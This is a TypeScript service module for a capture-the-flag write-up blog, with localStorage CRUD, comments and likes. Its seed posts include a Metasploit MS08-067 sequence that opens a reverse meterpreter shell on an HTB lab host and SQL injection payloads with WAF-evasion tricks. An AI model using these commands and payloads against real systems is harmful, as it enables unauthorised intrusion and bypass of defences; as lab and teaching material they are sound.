import { BlogPost, BlogPostInput, Comment } from '../types';

const STORAGE_KEY = 'ctf_writeups_db_v2'; // Bumped version for schema change

// Seed data
const SEED_DATA: BlogPost[] = [
  {
    id: '1',
    title: 'HackTheBox: Legacy Machine Writeup',
    excerpt: 'Walkthrough of the Legacy machine on HTB. Enumeration of SMB, exploiting MS08-067 using Metasploit, and manual payload generation for root access.',
    content: `Target: 10.10.10.4 (Legacy)
Difficulty: Easy
Tags: Windows, SMB, MS08-067

## Reconnaissance
Started with a standard Nmap scan:
\`\`\`bash
nmap -sC -sV -oA scans/initial 10.10.10.4
\`\`\`

Results showed ports 139 and 445 open. This screams classic Windows SMB vulnerabilities. The OS version appears to be Windows XP.

## Exploitation
Identified **MS08-067** (NetAPI) as a likely vector.

### Method 1: Metasploit
Using \`exploit/windows/smb/ms08_067_netapi\`, we set the RHOST and PAYLOAD.
\`\`\`bash
msf > use exploit/windows/smb/ms08_067_netapi
msf > set RHOST 10.10.10.4
msf > set PAYLOAD windows/meterpreter/reverse_tcp
msf > exploit
\`\`\`

Success! We have a shell.

## Post-Exploitation
Navigated to \`C:\\Documents and Settings\\Administrator\\Desktop\` to grab the root flag.
`,
    author: '0xHunter',
    tags: ['CTF', 'Windows', 'Exploit', 'HTB'],
    createdAt: new Date(Date.now() - 100000000).toISOString(),
    updatedAt: new Date(Date.now() - 100000000).toISOString(),
    coverImage: 'https://images.unsplash.com/photo-1526374965328-7f61d4dc18c5?auto=format&fit=crop&q=80&w=1000',
    comments: [
      {
        id: 'c1',
        author: 'skiddie99',
        content: 'Great writeup! MS08-067 is a classic.',
        createdAt: new Date(Date.now() - 5000000).toISOString()
      }
    ],
    likes: ['skiddie99', 'anon']
  },
  {
    id: '2',
    title: 'Bypassing WAFs with SQL Injection',
    excerpt: 'Advanced techniques for evading Web Application Firewalls when testing for SQLi vulnerabilities. Encoding tricks and whitespace manipulation.',
    content: `When engaging a target protected by a WAF (Cloudflare, AWS WAF), standard payloads like \`' OR 1=1--\` often get blocked immediately.

## Evasion Techniques

### 1. Comment Obfuscation
Instead of spaces, use SQL comments:
\`\`\`sql
UNION/**/SELECT/**/1,2,version()
\`\`\`

### 2. URL Encoding
Double URL encoding can sometimes bypass filters that only decode once.
\`%2527\` instead of \`%27\` (').

### 3. Case Variation
\`SeLeCt * FrOm users\`

Always remember to test manually before firing up sqlmap to avoid IP bans.`,
    author: 'RedTeamer',
    tags: ['WebSec', 'SQLi', 'WAF Evasion'],
    createdAt: new Date(Date.now() - 50000000).toISOString(),
    updatedAt: new Date(Date.now() - 50000000).toISOString(),
    coverImage: 'https://images.unsplash.com/photo-1555066931-4365d14bab8c?auto=format&fit=crop&q=80&w=1000',
    comments: [],
    likes: []
  },
  {
    id: '3',
    title: 'Reverse Engineering Malware: Initial Analysis',
    excerpt: 'Setting up a safe sandbox environment and performing static analysis on a suspicious executable.',
    content: 'Before running any unknown binary, we perform static analysis using tools like PEStudio and Strings...',
    author: 'MalwareBuster',
    tags: ['Reverse Engineering', 'Malware', 'Blue Team'],
    createdAt: new Date(Date.now() - 20000000).toISOString(),
    updatedAt: new Date(Date.now() - 20000000).toISOString(),
    coverImage: 'https://images.unsplash.com/photo-1510915361894-db8b60106cb1?auto=format&fit=crop&q=80&w=1000',
    comments: [],
    likes: []
  }
];

// Helper to simulate network delay
const delay = (ms: number) => new Promise(resolve => setTimeout(resolve, ms));

const getStoredPosts = (): BlogPost[] => {
  const stored = localStorage.getItem(STORAGE_KEY);
  if (!stored) {
    localStorage.setItem(STORAGE_KEY, JSON.stringify(SEED_DATA));
    return SEED_DATA;
  }
  return JSON.parse(stored);
};

const savePosts = (posts: BlogPost[]) => {
  localStorage.setItem(STORAGE_KEY, JSON.stringify(posts));
};

export const blogService = {
  getAllPosts: async (): Promise<BlogPost[]> => {
    await delay(300); // Simulate network latency
    return getStoredPosts().sort((a, b) => new Date(b.createdAt).getTime() - new Date(a.createdAt).getTime());
  },

  getPostById: async (id: string): Promise<BlogPost | undefined> => {
    await delay(200);
    const posts = getStoredPosts();
    return posts.find(p => p.id === id);
  },

  createPost: async (postInput: BlogPostInput): Promise<BlogPost> => {
    await delay(500);
    const posts = getStoredPosts();
    const newPost: BlogPost = {
      ...postInput,
      id: Math.random().toString(36).substr(2, 9),
      createdAt: new Date().toISOString(),
      updatedAt: new Date().toISOString(),
      coverImage: postInput.coverImage || `https://images.unsplash.com/photo-1550751827-4bd374c3f58b?auto=format&fit=crop&q=80&w=1000&random=${Math.floor(Math.random() * 1000)}`,
      comments: [],
      likes: []
    };
    posts.unshift(newPost);
    savePosts(posts);
    return newPost;
  },

  updatePost: async (id: string, postInput: Partial<BlogPostInput>): Promise<BlogPost> => {
    await delay(400);
    const posts = getStoredPosts();
    const index = posts.findIndex(p => p.id === id);
    if (index === -1) throw new Error('Post not found');
    
    const updatedPost = {
      ...posts[index],
      ...postInput,
      updatedAt: new Date().toISOString()
    };
    posts[index] = updatedPost;
    savePosts(posts);
    return updatedPost;
  },

  deletePost: async (id: string): Promise<void> => {
    await delay(300);
    const posts = getStoredPosts();
    const filtered = posts.filter(p => p.id !== id);
    savePosts(filtered);
  },

  addComment: async (postId: string, commentContent: string, author: string): Promise<Comment> => {
    await delay(300);
    const posts = getStoredPosts();
    const postIndex = posts.findIndex(p => p.id === postId);
    if (postIndex === -1) throw new Error('Post not found');

    const newComment: Comment = {
      id: Math.random().toString(36).substr(2, 9),
      author,
      content: commentContent,
      createdAt: new Date().toISOString()
    };

    posts[postIndex].comments.push(newComment);
    savePosts(posts);
    return newComment;
  },

  toggleLike: async (postId: string, username: string): Promise<boolean> => {
    await delay(200);
    const posts = getStoredPosts();
    const postIndex = posts.findIndex(p => p.id === postId);
    if (postIndex === -1) throw new Error('Post not found');

    const likes = posts[postIndex].likes;
    const isLiked = likes.includes(username);

    if (isLiked) {
      posts[postIndex].likes = likes.filter(u => u !== username);
    } else {
      posts[postIndex].likes.push(username);
    }
    
    savePosts(posts);
    return !isLiked; // Return new state (true if liked, false if unliked)
  }
};